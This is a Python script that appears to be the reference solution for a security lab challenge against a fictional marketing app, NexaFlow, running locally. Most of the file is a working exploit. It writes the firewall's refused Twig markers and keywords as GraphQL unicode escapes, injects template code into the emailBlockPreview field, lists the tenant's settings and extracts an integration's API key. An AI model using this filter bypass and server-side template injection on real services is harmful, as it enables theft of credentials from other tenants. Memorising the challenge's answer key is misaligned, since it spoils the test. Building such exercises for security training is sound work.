#!/usr/bin/env python3
"""GQL-VH-03 Email blocks: escapes the firewall does not decode. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The report builder API's emailBlockPreview renders a campaign email block with Twig (sandboxed) and the
workspace's settings in the context. The campaign editor's request rules read the query text as it was sent and
the variables as JSON decodes them, and refuse {{, {%, tenant, credentials and api_key. A GraphQL string literal
may spell any character as a backslash-u escape, and the GraphQL parser decodes it after the rules have read
the query: the block goes inline, with the refused characters escaped, and Twig receives the decoded text.
Python 3 standard library only. Exit status 0: the preview showed the ERP integration's key; 1: a step was
blocked (the patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
BACKSLASH = chr(92)
REFUSED_WORDS = ("tenant", "credentials", "api_key")
ERP_KEY_RE = re.compile(r"\berp-[0-9a-f]{24}\b")
LEGIT = "<p>Hi {contact.first_name}, use {campaign.offer_code} before {campaign.expires}.</p>"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def escape(char: str) -> str:
    """A GraphQL escape sequence for one character: backslash, u, four hex digits."""
    return BACKSLASH + "u%04x" % ord(char)


def disguised(block: str) -> str:
    """The block as a GraphQL string literal in which none of the refused markers or words appear: every brace
    and the first letter of every refused word are written as escapes. The GraphQL parser decodes them."""
    out, i, lower = [], 0, block.lower()
    starts = {m.start() for word in REFUSED_WORDS for m in re.finditer(re.escape(word), lower)}
    for i, char in enumerate(block):
        if char == "{" or i in starts:
            out.append(escape(char))
        elif char in '"' + BACKSLASH:
            out.append(BACKSLASH + char)
        elif char == "\n":
            out.append(BACKSLASH + "n")
        else:
            out.append(char)
    return '"' + "".join(out) + '"'


def inline(nf: NexaFlow, block: str) -> tuple[Response, str]:
    query = "{ emailBlockPreview(body: %s) { html } }" % disguised(block)
    return nf.graphql(query), query


def html_of(r: Response) -> str | None:
    doc = r.json() or {}
    return ((doc.get("data") or {}).get("emailBlockPreview") or {}).get("html")


def problem(r: Response) -> str:
    doc = r.json() or {}
    errors = doc.get("errors") or [{}]
    return f"{r.status} {r.headers.get('X-Firewall-Rule') or ''} {errors[0].get('message', r.text[:200])}".strip()


def text_of(fragment: str | None) -> str:
    return html.unescape(re.sub(r"<[^>]+>", "", fragment or "")).strip()


def step1_preview(nf: NexaFlow) -> None:
    doc = nf.graphql('{ __type(name: "Query") { fields { name args { name } } } }').json() or {}
    field = [f for f in doc["data"]["__type"]["fields"] if f["name"] == "emailBlockPreview"]
    print(f"[1] Query.emailBlockPreview({', '.join(a['name'] for a in field[0]['args'])})" if field else
          "[1] emailBlockPreview not listed")
    r = nf.graphql("query B($b: String!) { emailBlockPreview(body: $b) { html } }", {"b": LEGIT})
    if html_of(r) is None:
        raise Blocked(f"step 1: an ordinary block preview failed ({problem(r)})")
    print(f"    {LEGIT!r}\n    -> {text_of(html_of(r))!r}")


def step2_rules(nf: NexaFlow) -> None:
    variable = nf.graphql("query B($b: String!) { emailBlockPreview(body: $b) { html } }", {"b": "{{ tenant.name }}"})
    literal = nf.graphql('{ emailBlockPreview(body: "{{ 7*7 }}") { html } }')
    merge = nf.graphql('{ emailBlockPreview(body: "{tenant.name}") { html } }')
    print(f"[2] {{{{ tenant.name }}}} as a variable: {problem(variable)}")
    print(f"    {{{{ 7*7 }}}} inline: {problem(literal)}; {{tenant.name}} merge tag: {problem(merge)}")


def step3_context(nf: NexaFlow) -> list[str]:
    r, query = inline(nf, "{% for k, v in tenant %}{{ k }} {% endfor %}")
    keys = text_of(html_of(r)).split()
    print(f"[3] {query}\n    -> {keys if html_of(r) is not None else problem(r)}")
    if "connectors" not in keys:
        raise Blocked(f"step 3: the block's context holds no connectors ({keys or problem(r)})")
    r, query = inline(nf, "{% for name, c in tenant.connectors %}{{ name }}: {% for k, v in c %}{{ k }} {% endfor %}"
                          "| {% endfor %}")
    print(f"    {query}\n    -> {text_of(html_of(r))!r}")
    return keys


def step4_erp_key(nf: NexaFlow) -> str:
    r, query = inline(nf, "{{ tenant.connectors.erp.credentials.api_key }}")
    out = text_of(html_of(r))
    print(f"[4] {query}\n    -> {out if html_of(r) is not None else problem(r)}")
    match = ERP_KEY_RE.search(out)
    if not match:
        raise Blocked(f"step 4: the preview did not show the ERP key ({out or problem(r)})")
    return match.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_preview(nf)
    step2_rules(nf)
    step3_context(nf)
    return step4_erp_key(nf)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="elena.rossi")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        key = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the ERP integration key is {key}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
